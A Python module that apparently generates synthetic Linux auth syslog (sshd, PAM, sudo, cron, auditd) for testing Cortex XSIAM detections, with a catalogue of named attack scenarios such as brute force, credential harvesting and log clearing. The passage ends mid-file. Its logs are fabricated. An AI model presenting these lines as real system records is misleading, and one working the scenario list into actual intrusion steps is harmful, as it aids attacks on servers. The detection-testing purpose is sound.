# modules/linux_auth.py
# Linux authentication syslog (sshd, PAM, sudo, su, cron, systemd-logind, shadow-utils,
# pam_duo, and the audisp-syslog copy of auditd records) for the XSIAM linux_linux_raw
# dataset.
#
# Collection: a Broker VM Syslog applet, Format=Raw, Vendor=linux, Product=linux, on its
# own port (linux_auth_config.syslog_port, 1520). Plain syslog has no routing key in the
# body, so this source is kept apart from the other syslog listeners by port, as ESXi is.
# The Marketplace "Linux Events Collection" pack parses and models it:
#   - Parsing: an RFC 3339 / ISO 8601 stamp with an offset sets _time exactly. An RFC 3164
#     stamp ("Dec  4 21:45:00") is read as UTC, so a server logging local time would land
#     hours off. Every line here is ISO 8601 in UTC ("+00:00"), the rsyslog high-precision
#     file format, from servers set to UTC as the pack's README recommends.
#   - Modeling: the auth branch takes syslog facilities 4 (auth), 10 (authpriv) and 13;
#     the cron branch takes 9; everything else falls to the generic branch. The facility
#     on each line is the one the daemon really uses (sshd AUTH on Ubuntu and AUTHPRIV on
#     RHEL, pam_unix and sudo AUTHPRIV, systemd-logind and shadow-utils AUTH, cron CRON,
#     audisp-syslog USER, systemd and chronyd DAEMON, kernel/ufw KERN). The daemon and
#     kernel lines land in the pack's generic branch: host, process and message only.
#
# Analytics: Cortex publishes no analytic for this data source (it is not in "Alerts by
# data source"). Every threat feeds correlation rules and hunting only, so ANALYTIC_ALERTS
# is empty and nothing is offered on demand. Keys carry the wip_ prefix until a rule built
# on them has been seen to alert.
#
# Estate: the servers come from linux_auth_config.hosts. The three published web servers
# are the Apache httpd module's servers (same addresses), so the web logs, the firewall's
# DMZ traffic and these SSH logs describe the same machines. People are the estate's own
# users (SSSD-joined to AD, short names, UIDs from the user's domain RID), drawn only from
# the departments that administer each kind of server.

from integrations.org import ORG
import base64
import hashlib
import random
import time
import zlib
from datetime import datetime, timedelta, timezone

try:
    from modules import mgmt_plane
    from modules.azure_common import activity_weight, eastern_now
    from modules.session_utils import (correlated_or_random_user, focus_source_ip,
                                        get_user_by_name, pickable_users,
                                        random_external_ip, rare_external_ip, user_rid,
                                        xfeed_publish)
except ImportError:
    import mgmt_plane
    from azure_common import activity_weight, eastern_now
    from session_utils import (correlated_or_random_user, focus_source_ip,
                               get_user_by_name, pickable_users,
                               random_external_ip, rare_external_ip, user_rid,
                               xfeed_publish)


NAME = "Linux Auth"
DESCRIPTION = ("Simulates Linux auth syslog (sshd, PAM, sudo, cron, useradd, auditd) for the "
               "XSIAM linux_linux_raw dataset.")
XSIAM_PARSER = "linux_linux_raw"
CONFIG_KEY = "linux_auth_config"
XSIAM_VENDOR = "linux"
XSIAM_PRODUCT = "linux"
NATIVE_TRANSPORT = "syslog"
SOURCE_IDENTIFIER = "af01292940d7426594d3d3e55ae17ee0"   # Cribl generic UUID -> linux_linux_raw

# A dozen servers with cron, Ansible, deploys and admins: busier than ESXi, far below the
# 1/s default. linux_auth_config.event_interval overrides it.
EVENT_INTERVAL = 15.0

# No Cortex analytic reads linux_linux_raw: nothing is offered on demand.
ANALYTIC_ALERTS = {}

last_threat_event_time = 0

# ── Syslog facilities and severities ──────────────────────────────────────────
_KERN, _USER, _MAIL, _DAEMON, _AUTH, _SYSLOG, _CRON, _AUTHPRIV = 0, 1, 2, 3, 4, 5, 9, 10
_ALERT, _ERR, _WARNING, _NOTICE, _INFO = 1, 3, 4, 5, 6


def _pri(facility, severity):
    return facility * 8 + severity


# ── Threat catalog ─────────────────────────────────────────────────────────────
_THREATS = [
    {"event": "ssh_brute_force",   "weight": 16},
    {"event": "ssh_user_spray",    "weight": 12},
    {"event": "root_ssh_external", "weight": 6},
    {"event": "sudo_brute",        "weight": 10},
    {"event": "sudo_shell",        "weight": 10},
    {"event": "authorized_keys",   "weight": 7},
    {"event": "cron_persistence",  "weight": 7},
    {"event": "user_backdoor",     "weight": 6},
    {"event": "kernel_module_load", "weight": 5},
    {"event": "promiscuous_sniff", "weight": 5},
    {"event": "ssh_lateral_hop",   "weight": 7},
    {"event": "audit_tamper",      "weight": 5},
    {"event": "firewall_disable",  "weight": 5},
    {"event": "disable_security_tools", "weight": 6},
    {"event": "lolbin_exec",       "weight": 5},
    {"event": "memfd_exec",        "weight": 4},
    {"event": "credential_harvest", "weight": 6},
    {"event": "proc_mem_dump",     "weight": 5},
    {"event": "process_masquerade", "weight": 4},
    {"event": "path_hijack",       "weight": 4},
    {"event": "selinux_permissive", "weight": 4},
    {"event": "clock_change",      "weight": 3},
    {"event": "sudo_group_add",    "weight": 6},
    {"event": "systemd_persistence", "weight": 6},
    {"event": "faillock_lockout",  "weight": 6},
    {"event": "privileged_container", "weight": 4},
    {"event": "cryptominer",       "weight": 5},
    {"event": "setuid_crash_loop", "weight": 3},
    {"event": "ptrace_attach",     "weight": 3},
    {"event": "suid_backdoor",     "weight": 5},
    {"event": "ld_preload",        "weight": 4},
    {"event": "root_password_su",  "weight": 5},
    {"event": "sshd_backdoor_config", "weight": 4},
    {"event": "internal_ssh_scan", "weight": 5},
    {"event": "internal_password_spray", "weight": 5},
    {"event": "log_clearing",      "weight": 5},
    {"event": "su_brute",          "weight": 6},
    {"event": "sudoers_nopasswd",  "weight": 5},
    {"event": "pam_backdoor",      "weight": 4},
    {"event": "wtmp_tamper",       "weight": 4},
    {"event": "account_manipulation", "weight": 4},
    {"event": "linux_killchain",   "weight": 2},
    {"event": "linux_ransomware_chain", "weight": 2},
    {"event": "linux_fileless_implant", "weight": 2},
    {"event": "linux_cred_theft_lateral", "weight": 2},
    {"event": "linux_c2_crossfeed", "weight": 2},
    {"event": "linux_cred_to_cloud", "weight": 2},
    {"event": "linux_to_ad_lateral", "weight": 2},
    {"event": "linux_exfil_to_sharepoint", "weight": 2},
]


def get_threat_names():
    """Every threat name; long-running sessions emit them all."""
    return [t["event"] for t in _THREATS]


def get_threat_info():
    """Same shape the ESXi and firewall modules expose. None is analytic, so the
    on-demand list stays empty."""
    return [{"event": t["event"], "display_name": t["event"], "analytic": False,
             "xsiam_alert": None, "weight": t["weight"]} for t in _THREATS]


# ── Config ──────────────────────────────────────────────────────────────────────

def _conf(config):
    return (config or {}).get(CONFIG_KEY, {}) or {}


def _hosts(config):
    """The Linux servers. Without a configured inventory, the Apache module's published
    web servers are the only Linux machines the estate is known to have."""
    hosts = [h for h in _conf(config).get("hosts") or []
             if isinstance(h, dict) and h.get("hostname") and h.get("ip")]
    if hosts:
        return hosts
    ips = (config.get("apache_config") or {}).get("server_ips") or ["10.0.10.50"]
    return [{"hostname": f"cmh-web{i + 1:02d}", "ip": ip, "role": "web", "distro": "ubuntu"}
            for i, ip in enumerate(ips)]


def _exposed_hosts(config):
    """Servers whose sshd is reachable from the internet (the partner SFTP server)."""
    return [h for h in _hosts(config) if h.get("exposed")] or _hosts(config)[:1]


def _hosts_by_role(config, *roles):
    return [h for h in _hosts(config) if h.get("role") in roles]


# Which departments administer which kind of server. IT reaches everything.
_ROLE_DEPTS = {
    "web":        ("IT", "DevOps", "Engineering"),
    "app":        ("IT", "DevOps", "Engineering"),
    "db":         ("IT", "DevOps", "DataScience"),
    "ci":         ("IT", "DevOps"),
    "scm":        ("IT", "DevOps"),
    "monitoring": ("IT", "DevOps", "Engineering"),
    "automation": ("IT", "DevOps"),
    "log":        ("IT", "Security"),
    "sftp":       ("IT",),
}
# Share of each department that holds a Linux login at all (a stable subset, so the same
# few people keep appearing). Engineering is large and mostly works in the cloud.
_DEPT_SHARE = {"IT": 60, "DevOps": 70, "Security": 35, "DataScience": 15, "Engineering": 4}

# Local accounts and where they come from.
_LOCAL_UIDS = {"root": 0, "ansible": 1001, "deploy": 1002, "svc_backup": 1003, "svc_nessus": 1004,
               "postgres": 26}


def _h(s):
    return zlib.crc32(s.encode())


def _stable(seed, lo, hi):
    return lo + _h(seed) % (hi - lo + 1)


# ── Time and line building ──────────────────────────────────────────────────────

def _ts(dt):
    """rsyslog RFC 3339 high-precision stamp, UTC: 2026-12-04T21:45:00.123456+00:00."""
    return dt.strftime("%Y-%m-%dT%H:%M:%S.") + f"{dt.microsecond:06d}+00:00"


class _Seq:
    """Lines of one burst on one host, laid out on a relative clock and shifted at the
    end so the LAST line is stamped now: a sequence never runs past wall clock."""

    def __init__(self, host):
        self.host = host
        self.t = 0.0
        self.items = []
        self.sudo_cached = set()       # users whose sudo timestamp is fresh in this session
        self.hooks = []                # (t, fn(epoch)) run with each point's real time
        self.opened = {}               # sshd pid -> epoch of the Accepted line

    def hook(self, fn):
        """Run fn(epoch) at lines() time with the clock time of this point in the burst:
        how other feeds learn when an SSH session or a Kerberos request happened."""
        self.hooks.append((self.t, fn))

    def gap(self, lo, hi=None):
        self.t += lo if hi is None else random.uniform(lo, hi)

    def add(self, facility, severity, tag, msg):
        """msg is a string, or a callable taking the line's datetime (audit stamps)."""
        self.t += random.uniform(0.0005, 0.03)
        self.items.append((self.t, _pri(facility, severity), tag, msg))

    def lines(self, end_ago=0.0):
        """end_ago: seconds before now that the last line lands, for a burst on one host
        that comes before another host's burst in the same event."""
        now = datetime.now(timezone.utc) - timedelta(seconds=end_ago)
        out = []
        for t, pri, tag, msg in self.items:
            dt = now - timedelta(seconds=self.t - t)
            body = msg(dt) if callable(msg) else msg
            out.append(f"<{pri}>{_ts(dt)} {self.host['hostname']} {tag}: {body}")
        for t, fn in self.hooks:
            fn((now - timedelta(seconds=self.t - t)).timestamp())
        return out


def _rhel(host):
    return host.get("distro") == "rhel"


def _sshd_fac(host):
    """sshd_config SyslogFacility: AUTH on Debian/Ubuntu, AUTHPRIV on RHEL."""
    return _AUTHPRIV if _rhel(host) else _AUTH


def _logind_pid(host):
    return _stable("logind:" + host["hostname"], 600, 1400)


def _systemd_ident(host, unit, description):
    """How systemd names a unit in its job messages. Debian and Ubuntu build systemd with
    status-unit-format-default=combined ("unit - Description"); CentOS Stream / RHEL 9
    keep the upstream default, the description alone."""
    return description if _rhel(host) else f"{unit} - {description}"


def _systemd(seq, msg, severity=_INFO):
    """systemd[1] through rsyslog: facility daemon."""
    seq.add(_DAEMON, severity, "systemd[1]", msg)


# rsyslog's own version string: Ubuntu 24.04 ships 8.2312.0, RHEL 9 adds its release.
_RSYSLOG_VERSION = {"ubuntu": "8.2312.0", "rhel": "8.2310.0-4.el9"}


def _rsyslogd(seq, what, xpid=None):
    """rsyslogd's internal messages (start, HUP, exit): facility syslog, no PID in the tag."""
    h = seq.host
    xpid = xpid or _stable("rsyslogd:" + h["hostname"], 600, 1400)
    seq.add(_SYSLOG, _INFO, "rsyslogd",
            f'[origin software="rsyslogd" swVersion="{_RSYSLOG_VERSION[_distro(h)]}" '
            f'x-pid="{xpid}" x-info="https://www.rsyslog.com"] {what}')


def _iface(host):
    """VMXNET3 NIC name: ens160 on the Ubuntu VMs, ens192 on the RHEL ones."""
    return host.get("iface") or ("ens192" if _rhel(host) else "ens160")


def _mac(seed):
    """A stable VMware MAC (OUI 00:50:56)."""
    c = _h("mac:" + seed)
    return f"00:50:56:{(c >> 16) & 0x3f:02x}:{(c >> 8) & 0xff:02x}:{c & 0xff:02x}"


def _gateway(host):
    return host["ip"].rsplit(".", 1)[0] + ".1"


def _kernel(seq, severity, msg):
    """A kernel line through rsyslog imklog. keepKernelTimestamp is off by default, so the
    [uptime] prefix is not kept."""
    seq.add(_KERN, severity, "kernel", msg)


def _ufw_line(host, label, src, dst, proto_tail, ttl, dst_mac=None):
    return (f"[{label}] IN={_iface(host)} OUT= MAC={dst_mac or _mac(host['hostname'])}:"
            f"{_mac('gw:' + _gateway(host))}:08:00 SRC={src} DST={dst} {proto_tail.format(ttl=ttl)}")


class _UfwLimit:
    """ufw's `limit 22/tcp`: the recent module drops a source's 6th new connection inside
    30 s, and the drop is logged as [UFW LIMIT BLOCK] at most 3/min (burst 5). Hosts without
    `firewall: ufw` never block."""

    def __init__(self, seq, src):
        self.seq, self.src = seq, src
        self.on = seq.host.get("firewall") == "ufw"
        self.hits = []
        self.tokens, self.refill_at = 5.0, 0.0

    def connect(self, port):
        """True when the SYN reaches sshd; False (and a log line, rate-limited) when dropped."""
        if not self.on:
            return True
        now = self.seq.t
        self.hits = [t for t in self.hits if now - t < 30] + [now]
        if len(self.hits) < 6:
            return True
        self.tokens = min(5.0, self.tokens + (now - self.refill_at) / 20.0)
        self.refill_at = now
        if self.tokens >= 1:
            self.tokens -= 1
            h = self.seq.host
            _kernel(self.seq, _WARNING, _ufw_line(
                h, "UFW LIMIT BLOCK", self.src, h["ip"],
                f"LEN=60 TOS=0x00 PREC=0x00 TTL={{ttl}} ID={random.randint(1, 65535)} DF PROTO=TCP "
                f"SPT={port} DPT=22 WINDOW=64240 RES=0x00 SYN URGP=0", ttl=random.randint(42, 54)))
        return False


_LOGIN_SEQ = {}


def _login_session(host):
    """systemd-logind session numbers are a per-host running counter."""
    n = _LOGIN_SEQ.get(host["hostname"]) or _stable("ses:" + host["hostname"], 2000, 30000)
    _LOGIN_SEQ[host["hostname"]] = n + 1
    return n


def _pid():
    return random.randint(20000, 990000)


def _port():
    return random.randint(32768, 60999)


def _fingerprint(seed):
    """An OpenSSH SHA256 key fingerprint (43 base64 chars, no padding), stable per seed."""
    return base64.b64encode(hashlib.sha256(seed.encode()).digest()).decode().rstrip("=")


def _key(account, seed=None):
    kind = "RSA" if _h("kt:" + (seed or account)) % 4 == 0 else "ED25519"
    return f"{kind} SHA256:{_fingerprint('key:' + (seed or account))}"


# ── People ───────────────────────────────────────────────────────────────────────

_PEOPLE = {}


def _profiles(config, ctx):
    return ctx if ctx else (config.get("user_profiles") or {})


def _linux_people(config, ctx):
    """Users who hold a Linux login: a stable share of the departments that run servers.
    Cached per roster and size (onboarding grows it)."""
    src = _profiles(config, ctx)
    key = id(src)
    hit = _PEOPLE.get(key)
    if hit and hit[0] is src and hit[1] == len(src):
        return hit[2]
    names = pickable_users(src) if ctx else list(src)
    people = []
    for u in names:
        dept = (src.get(u) or {}).get("department")
        share = _DEPT_SHARE.get(dept)
        if share and _h("lnx:" + u) % 100 < share:
            people.append(u)
    _PEOPLE[key] = (src, len(src), people)
    return people


def _dept(config, ctx, user):
    return (_profiles(config, ctx).get(user) or {}).get("department")


def _user_hosts(config, ctx, user):
    """The 1-4 servers this person works on, out of the ones their department runs."""
    dept = _dept(config, ctx, user)
    allowed = [h for h in _hosts(config)
               if dept in _ROLE_DEPTS.get(h.get("role"), ("IT",)) or dept == "IT"]
    if not allowed:
        return []
    allowed.sort(key=lambda h: _h(f"uh:{user}:{h['hostname']}"))
    return allowed[:1 + _h("nh:" + user) % 4]


def _uid(user):
    """Local accounts keep their fixed UID. Domain users get SSSD's algorithmic ID
    mapping, slice base + RID, so the UID lines up with the Windows SID."""
    if user in _LOCAL_UIDS:
        return _LOCAL_UIDS[user]
    rid = user_rid(user)
    if rid is None:                     # a local account outside the directory (partners)
        return _stable("luid:" + user, 1100, 1199)
    return 1870800000 + rid


def _person(config, ctx, host=None):
    """(username, source_ip) of a person with a Linux login, preferring someone active
    right now so the SSH session lines up with their other feeds. Under Bad User the
    one-user roster makes this the target, from their own computer."""
    people = _linux_people(config, ctx)
    user = None
    if ctx and random.random() < 0.4:
        info = correlated_or_random_user(ctx, preferred_device_type="workstation")
        if info and info.get("username") in people:
            user = info["username"]
    if user is None:
        if host is not None:
            here = [u for u in people
                    if host["hostname"] in {h["hostname"] for h in _user_hosts(config, ctx, u)}]
            people = here or people
        if people:
            user = random.choice(people)
        elif ctx:                       # Bad User roster outside the server departments
            user = random.choice(pickable_users(ctx))
        else:
            user = "it.admin"
    return user, _person_source(config, ctx, user)


def _person_source(config, ctx, user):
    focused = focus_source_ip()
    if focused:
        return focused
    info = get_user_by_name(ctx, user, "workstation") if ctx else None
    own = (info or {}).get("ip")
    admin_dept = _dept(config, ctx, user) in ("IT", "DevOps", "Security")
    if not own or (admin_dept and random.random() < 0.55):
        return mgmt_plane.admin_source(config)
    return own


def _auth_method(user):
    """Stable per person: some use keys, the rest password + Duo (pam_duo)."""
    return "publickey" if _h("am:" + user) % 3 == 0 else "keyboard-interactive/pam"


def _home(user):
    return "/root" if user == "root" else f"/home/{user}"


# ── Line groups ──────────────────────────────────────────────────────────────────

def _domain_user(user):
    """An AD account resolved through SSSD (not a local /etc/passwd account)."""
    return user not in _LOCAL_UIDS and user_rid(user) is not None


def _pam_auth(seq, tag, service, tty, user, ok, rhost="", logname="", uid=0, ruser=""):
    """The auth stack's verdict on a password. Domain users go through pam_sss:
      - Ubuntu's common-auth tries pam_unix first, which fails (no local shadow entry)
        and logs it, then pam_sss decides.
      - RHEL's authselect sssd profile skips pam_unix for non-local users
        (pam_localuser), so only pam_sss logs.
    Local accounts get pam_unix alone (a failure line; pam_unix logs no success)."""
    domain = _domain_user(user)
    ids = f"logname={logname} uid={uid} euid=0 tty={tty} ruser={ruser} rhost={rhost}"
    if not domain or not _rhel(seq.host):
        if not domain and ok:
            return
        seq.add(_AUTHPRIV, _NOTICE, tag,
                f"pam_unix({service}:auth): authentication failure; {ids}  user={user}")
    if not domain:
        return
    if ok:
        seq.add(_AUTHPRIV, _INFO, tag, f"pam_sss({service}:auth): authentication success; {ids} user={user}")
        _kerberos(seq, user)
    else:
        seq.add(_AUTHPRIV, _NOTICE, tag, f"pam_sss({service}:auth): authentication failure; {ids} user={user}")
        seq.add(_AUTHPRIV, _NOTICE, tag,
                f"pam_sss({service}:auth): received for user {user}: 7 (Authentication failure)")


def _kerberos(seq, user):
    """SSSD's krb5_child gets the user a TGT from the DC with their password, then checks it
    with a ticket for the server's own host principal (krb5_validate, the AD provider
    default). The Windows module logs both on the DC: 4768 and 4769 from this server's IP."""
    h = seq.host
    seq.hook(lambda ts: xfeed_publish("kerberos_password_logon", {
        "username": user, "client_ip": h["ip"], "host": h["hostname"], "ts": ts - 0.05}))


def _flow_open(seq, pid):
    seq.hook(lambda ts: seq.opened.__setitem__(pid, ts))


def _flow_close(seq, src, port, pid):
    """The finished SSH session as a firewall sees it: src:port -> server:22. Consumed by the
    firewall modules (topic network_flow), which log it with their own format."""
    h = seq.host

    def publish(ts):
        start = seq.opened.get(pid)
        if start is None:
            return
        xfeed_publish("network_flow", {
            "src_ip": src, "src_port": port, "dst_ip": h["ip"], "dst_port": 22, "proto": "tcp",
            "app": "ssh", "dst_host": h["hostname"], "start_ts": start, "end_ts": ts,
            "bytes_sent": random.randint(4000, 60000), "bytes_received": random.randint(6000, 400000)})
    seq.hook(publish)


_USER_MANAGER_DAY = {}


def _user_manager(seq, user, uid):
    """pam_systemd starts the user's slice, runtime dir and systemd --user manager on their
    first session. Throttled to the first logon per host per day: the stop half (10 s after
    the last session ends) and the manager's own unit lines are left out for volume."""
    h = seq.host
    key = (h["hostname"], user)
    day = datetime.now(timezone.utc).date()
    if _USER_MANAGER_DAY.get(key) == day:
        return
    _USER_MANAGER_DAY[key] = day
    rt = ("user-runtime-dir@%d.service" % uid, f"User Runtime Directory /run/user/{uid}")
    mgr = ("user@%d.service" % uid, f"User Manager for UID {uid}")
    _systemd(seq, "Created slice " + _systemd_ident(h, f"user-{uid}.slice", f"User Slice of UID {uid}") + ".")
    _systemd(seq, "Starting " + _systemd_ident(h, *rt) + "...")
    _systemd(seq, "Finished " + _systemd_ident(h, *rt) + ".")
    _systemd(seq, "Starting " + _systemd_ident(h, *mgr) + "...")
    seq.add(_AUTHPRIV, _INFO, f"(systemd)[{_pid()}]",
            f"pam_unix(systemd-user:session): session opened for user {user}(uid={uid}) by {user}(uid=0)")
    seq.gap(0.05, 0.4)
    _systemd(seq, "Started " + _systemd_ident(h, *mgr) + ".")


def _ssh_open(seq, user, src, method, pid, port, key=None, duo=True, uid=None):
    """A successful SSH logon: (pam_sss, pam_duo,) Accepted, pam session opened, logind
    session, (user manager,) session scope."""
    h = seq.host
    uid = _uid(user) if uid is None else uid
    if method == "keyboard-interactive/pam":
        _pam_auth(seq, f"sshd[{pid}]", "sshd", "ssh", user, True, rhost=src)
        if duo:
            seq.add(_AUTHPRIV, _INFO, f"sshd[{pid}]", f"Successful Duo login for '{user}' from {src}")
            if _domain_user(user):
                seq.hook(lambda ts: xfeed_publish("duo_unix_auth", {
                    "username": user, "client_ip": src, "host": h["hostname"], "ts": ts - 0.4}))
    tail = f": {key}" if method == "publickey" else ""
    seq.add(_sshd_fac(h), _INFO, f"sshd[{pid}]",
            f"Accepted {method} for {user} from {src} port {port} ssh2{tail}")
    _flow_open(seq, pid)
    seq.add(_AUTHPRIV, _INFO, f"sshd[{pid}]",
            f"pam_unix(sshd:session): session opened for user {user}(uid={uid}) by (uid=0)")
    sid = _login_session(h)
    seq.add(_AUTH, _INFO, f"systemd-logind[{_logind_pid(h)}]", f"New session {sid} of user {user}.")
    _user_manager(seq, user, uid)
    _systemd(seq, "Started " + _systemd_ident(h, f"session-{sid}.scope", f"Session {sid} of User {user}") + ".")
    return sid


def _ssh_close(seq, user, src, pid, port, sid):
    h = seq.host
    seq.add(_sshd_fac(h), _INFO, f"sshd[{pid}]",
            f"Received disconnect from {src} port {port}:11: disconnected by user")
    seq.add(_sshd_fac(h), _INFO, f"sshd[{pid}]", f"Disconnected from user {user} {src} port {port}")
    seq.add(_AUTHPRIV, _INFO, f"sshd[{pid}]", f"pam_unix(sshd:session): session closed for user {user}")
    _flow_close(seq, src, port, pid)
    lp = _logind_pid(h)
    seq.add(_AUTH, _INFO, f"systemd-logind[{lp}]", f"Session {sid} logged out. Waiting for processes to exit.")
    _systemd(seq, f"session-{sid}.scope: Deactivated successfully.")
    seq.add(_AUTH, _INFO, f"systemd-logind[{lp}]", f"Removed session {sid}.")


def _sudo(seq, user, cmd, tty=None, run_as="root", pwd=None):
    """A permitted sudo command (syslog_goodpri notice) with its pam session. cmd may be a
    callable taking the line's datetime."""
    where = f"TTY=pts/{tty} ; " if tty is not None else ""
    head = f"   {user} : {where}PWD={pwd or _home(user)} ; USER={run_as} ; COMMAND="
    if tty is not None and _domain_user(user) and user not in seq.sudo_cached:
        # The first sudo of a session asks for the password (timestamp_timeout 15 min).
        uid = _uid(user)
        _pam_auth(seq, "sudo", "sudo", f"/dev/pts/{tty}", user, True, logname=user, uid=uid, ruser=user)
        seq.gap(1, 4)
        seq.sudo_cached.add(user)
    seq.add(_AUTHPRIV, _NOTICE, "sudo",
            (lambda dt: head + cmd(dt)) if callable(cmd) else head + cmd)
    seq.add(_AUTHPRIV, _INFO, "sudo",
            f"pam_unix(sudo:session): session opened for user {run_as}(uid={_uid(run_as)}) "
            f"by {user}(uid={_uid(user)})")


def _sudo_end(seq, run_as="root"):
    seq.add(_AUTHPRIV, _INFO, "sudo", f"pam_unix(sudo:session): session closed for user {run_as}")


def _cron_tag(host, pid):
    return f"CROND[{pid}]" if _rhel(host) else f"CRON[{pid}]"


def _cron_run(seq, cmd, user="root"):
    h = seq.host
    pid = _pid()
    svc = "crond" if _rhel(h) else "cron"
    seq.add(_AUTHPRIV, _INFO, _cron_tag(h, pid),
            f"pam_unix({svc}:session): session opened for user {user}(uid={_uid(user)}) by (uid=0)")
    seq.add(_CRON, _INFO, _cron_tag(h, pid), f"({user}) CMD ({cmd})")
    seq.add(_AUTHPRIV, _INFO, _cron_tag(h, pid), f"pam_unix({svc}:session): session closed for user {user}")


def _audit(seq, path, key, auid, comm, exe, ses, nametype="NORMAL", syscall=257):
    """auditd SYSCALL + PATH records as the audisp-syslog plugin forwards them (LOG_USER).
    The audit stamp is the line's own time, so both records share one serial."""
    if not seq.host.get("auditd"):
        return
    serial = random.randint(100000, 999999)
    ppid, pid = _pid(), _pid()
    stamp = {}

    def syscall_rec(dt):
        stamp["e"] = f"{dt.timestamp():.3f}"
        return (f"type=SYSCALL msg=audit({stamp['e']}:{serial}): arch=c000003e syscall={syscall} "
                f"success=yes exit=3 a0=ffffff9c a1=7ffc{random.randint(0, 0xffffffff):08x} a2=441 "
                f"a3=1b6 items=2 ppid={ppid} pid={pid} auid={auid} uid=0 gid=0 euid=0 suid=0 "
                f"fsuid=0 egid=0 sgid=0 fsgid=0 tty=pts{ses % 4} ses={ses} comm=\"{comm}\" "
                f"exe=\"{exe}\" subj=unconfined_u:unconfined_r:unconfined_t:s0-s0:c0.c1023 "
                f"key=\"{key}\"")

    def path_rec(dt):
        return (f"type=PATH msg=audit({stamp.get('e', f'{dt.timestamp():.3f}')}:{serial}): item=1 "
                f"name=\"{path}\" inode={random.randint(100000, 9999999)} dev=fd:00 mode=0100600 "
                f"ouid=0 ogid=0 rdev=00:00 obj=system_u:object_r:admin_home_t:s0 "
                f"nametype={nametype} cap_fp=0 cap_fi=0 cap_fe=0 cap_fver=0 cap_frootid=0")

    seq.add(_USER, _INFO, "audispd", syscall_rec)
    seq.add(_USER, _INFO, "audispd", path_rec)


_SUBJ = "subj=unconfined_u:unconfined_r:unconfined_t:s0-s0:c0.c1023"


def _audit_execve(seq, argv, auid, ses, exe=None, key="exec"):
    """The SYSCALL/EXECVE/PROCTITLE triple auditd writes for a command (where auditd runs).
    PROCTITLE is the argv NUL-joined and hex-encoded, as auditd stores it."""
    if not seq.host.get("auditd"):
        return
    serial = random.randint(100000, 999999)
    ppid, pid = _pid(), _pid()
    exe = exe or argv[0]
    comm = exe.rsplit("/", 1)[-1]
    proctitle = chr(0).join(argv).encode().hex().upper()
    stamp = {}

    def syscall_rec(dt):
        stamp["e"] = f"{dt.timestamp():.3f}"
        return (f'type=SYSCALL msg=audit({stamp["e"]}:{serial}): arch=c000003e syscall=59 '
                f'success=yes exit=0 a0=7ffc{random.randint(0, 0xffffffff):08x} '
                f'a1=7ffc{random.randint(0, 0xffffffff):08x} a2=7ffc{random.randint(0, 0xffffffff):08x} '
                f'a3=0 items=2 ppid={ppid} pid={pid} auid={auid} uid=0 gid=0 euid=0 suid=0 fsuid=0 '
                f'egid=0 sgid=0 fsgid=0 tty=pts{ses % 4} ses={ses} comm="{comm}" exe="{exe}" '
                f'{_SUBJ} key="{key}"')

    def execve_rec(dt):
        args = " ".join(f'a{i}="{a}"' for i, a in enumerate(argv))
        e = stamp.get("e", f"{dt.timestamp():.3f}")
        return f'type=EXECVE msg=audit({e}:{serial}): argc={len(argv)} {args}'

    def proctitle_rec(dt):
        e = stamp.get("e", f"{dt.timestamp():.3f}")
        return f'type=PROCTITLE msg=audit({e}:{serial}): proctitle={proctitle}'

    seq.add(_USER, _INFO, "audispd", syscall_rec)
    seq.add(_USER, _INFO, "audispd", execve_rec)
    seq.add(_USER, _INFO, "audispd", proctitle_rec)


def _pub_ext_flow(seq, dst_ip, dst_port, app, bytes_sent, bytes_received, dur):
    """Publish the Linux host's OUTBOUND session to an internet address on the network_flow
    bus, so the firewall modules log it (Built+Teardown / traffic:end) and a rule can join
    the syslog story to a flow to the same rare destination."""
    h = seq.host

    def publish(ts):
        xfeed_publish("network_flow", {
            "src_ip": h["ip"], "src_port": _port(), "dst_ip": dst_ip, "dst_port": dst_port,
            "proto": "tcp", "app": app, "dst_host": dst_ip, "start_ts": ts - dur, "end_ts": ts,
            "bytes_sent": bytes_sent, "bytes_received": bytes_received, "external": True})
    seq.hook(publish)


def _audit_rec(seq, rtype, body):
    """One kernel audit record (CONFIG_CHANGE, MAC_STATUS) as audisp-syslog forwards it.
    Only where auditd runs."""
    if not seq.host.get("auditd"):
        return
    serial = random.randint(100000, 999999)
    seq.add(_USER, _INFO, "audispd",
            lambda dt: f"type={rtype} msg=audit({dt.timestamp():.3f}:{serial}): {body}")


def _systemctl_reload(seq, sid=None):
    """systemctl daemon-reload: PID 1 names the caller (systemd v255 log_caller), then
    reloads."""
    unit = f" (unit session-{sid}.scope)" if sid is not None else ""
    _systemd(seq, f"Reloading requested from client PID {_pid()} ('systemctl'){unit}...")
    _systemd(seq, "Reloading...")
    seq.gap(0.1, 0.6)
    _systemd(seq, f"Reloading finished in {random.randint(90, 600)} ms.")


def _gpasswd_add(seq, member, group):
    """gpasswd -a: one line per database it rewrites, then the summary (shadow-utils
    log_gpasswd_success). Under sudo the actor is root."""
    tag = f"gpasswd[{_pid()}]"
    seq.add(_AUTH, _INFO, tag, f"user {member} added by root to group {group} in /etc/group")
    seq.add(_AUTH, _INFO, tag, f"user {member} added by root to group {group} in /etc/gshadow")
    seq.add(_AUTH, _INFO, tag, f"user {member} added by root to group {group}")


def _container_up(seq, port_no):
    """A container's veth plugged into docker0 (kernel 6.8 bridge and netdev lines)."""
    new, peer = _veth(), _veth()
    _kernel(seq, _INFO, f"docker0: port {port_no}({new}) entered blocking state")
    _kernel(seq, _INFO, f"docker0: port {port_no}({new}) entered disabled state")
    _kernel(seq, _INFO, f"{new}: entered allmulticast mode")
    _kernel(seq, _INFO, f"{new}: entered promiscuous mode")
    seq.gap(0.05, 0.4)
    _kernel(seq, _INFO, f"eth0: renamed from {peer}")
    _kernel(seq, _INFO, f"docker0: port {port_no}({new}) entered blocking state")
    _kernel(seq, _INFO, f"docker0: port {port_no}({new}) entered forwarding state")
    return new


def _container_down(seq, cid, veth, port_no):
    """A container's task ends: containerd cleans up the shim, dockerd ignores the
    TaskDelete, the veth leaves docker0."""
    h = seq.host
    dpid = _stable("dockerd:" + h["hostname"], 900, 1600)
    cpid = _stable("containerd:" + h["hostname"], 700, 899)
    seq.add(_DAEMON, _INFO, f"containerd[{cpid}]",
            lambda dt: f'time="{_go_time(dt, True)}" level=warning msg="cleaning up after shim '
                       f'disconnected" id={cid} namespace=moby')
    seq.add(_DAEMON, _INFO, f"dockerd[{dpid}]",
            lambda dt: f'time="{_go_time(dt, False)}" level=info msg="ignoring event" container={cid} '
                       f'module=libcontainerd namespace=moby topic=/tasks/delete type="*events.TaskDelete"')
    _kernel(seq, _INFO, f"docker0: port {port_no}({veth}) entered disabled state")


# ── Benign ─────────────────────────────────────────────────────────────────────────

_ROLE_COMMANDS = {
